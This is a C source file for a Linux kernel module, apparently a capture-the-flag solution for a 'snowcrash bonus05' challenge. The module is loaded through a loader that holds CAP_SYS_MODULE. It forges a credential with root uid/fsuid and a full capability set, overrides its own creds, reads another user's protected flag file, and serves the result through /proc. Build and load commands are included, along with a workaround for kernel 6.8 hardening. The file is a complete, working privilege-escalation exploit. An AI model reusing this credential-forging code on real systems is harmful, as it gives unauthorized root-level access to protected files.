/*
 * rifec.c — bonus05 exploit kernel module.
 *
 * The /opt/snowcrash/bonus05/rife loader carries CAP_SYS_MODULE and loads any
 * .ko we hand it via finit_module(2) — i.e. arbitrary ring-0 code execution.
 * finit_module runs this module's init in the context of the loader process
 * (uid=bonus05), so a plain filp_open() on flagbonus05's 0400 flag fails with
 * -EACCES. We therefore build a root credential with a full capability set,
 * override the current creds for the duration of the read, and expose the
 * recovered flag at /proc/rifeflag2.
 *
 * NB kernel 6.8: prepare_kernel_cred(NULL) returns NULL (hardened), so we use
 * prepare_creds() and raise fsuid/caps by hand instead.
 *
 * Build:  make -C /lib/modules/$(uname -r)/build M=$(pwd) modules   (obj-m := rifec.o)
 * Load:   /opt/snowcrash/bonus05/rife $(pwd)/rifec.ko
 * Read:   cat /proc/rifeflag2
 */
#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/init.h>
#include <linux/proc_fs.h>
#include <linux/seq_file.h>
#include <linux/fs.h>
#include <linux/cred.h>
#include <linux/capability.h>
#include <linux/uidgid.h>

MODULE_LICENSE("GPL");
MODULE_AUTHOR("bonus05");
MODULE_DESCRIPTION("rife flag reader (manual cred)");

static char flagbuf[256];
static struct proc_dir_entry *ent;

static int rifec_show(struct seq_file *m, void *v)
{
    seq_printf(m, "%s", flagbuf);
    return 0;
}

static int __init rifec_init(void)
{
    struct file *f;
    loff_t pos = 0;
    ssize_t n;
    struct cred *newc;
    const struct cred *oldc;

    memset(flagbuf, 0, sizeof(flagbuf));

    newc = prepare_creds();
    if (!newc) {
        snprintf(flagbuf, sizeof(flagbuf), "prepare_creds failed\n");
        goto make_proc;
    }
    newc->fsuid = GLOBAL_ROOT_UID;
    newc->fsgid = GLOBAL_ROOT_GID;
    newc->uid   = GLOBAL_ROOT_UID;
    newc->euid  = GLOBAL_ROOT_UID;
    newc->cap_effective = CAP_FULL_SET;
    newc->cap_permitted = CAP_FULL_SET;

    oldc = override_creds(newc);

    f = filp_open("/home/flagbonus05/.flag", O_RDONLY, 0);
    if (IS_ERR(f)) {
        snprintf(flagbuf, sizeof(flagbuf), "open failed: %ld\n", PTR_ERR(f));
    } else {
        n = kernel_read(f, flagbuf, sizeof(flagbuf) - 1, &pos);
        if (n < 0)
            snprintf(flagbuf, sizeof(flagbuf), "read failed: %zd\n", n);
        else
            flagbuf[n] = '\0';
        filp_close(f, NULL);
    }

    revert_creds(oldc);
    put_cred(newc);

make_proc:
    ent = proc_create_single("rifeflag2", 0444, NULL, rifec_show);
    if (!ent)
        return -ENOMEM;
    return 0;
}

static void __exit rifec_exit(void)
{
    if (ent)
        remove_proc_entry("rifeflag2", NULL);
}

module_init(rifec_init);
module_exit(rifec_exit);
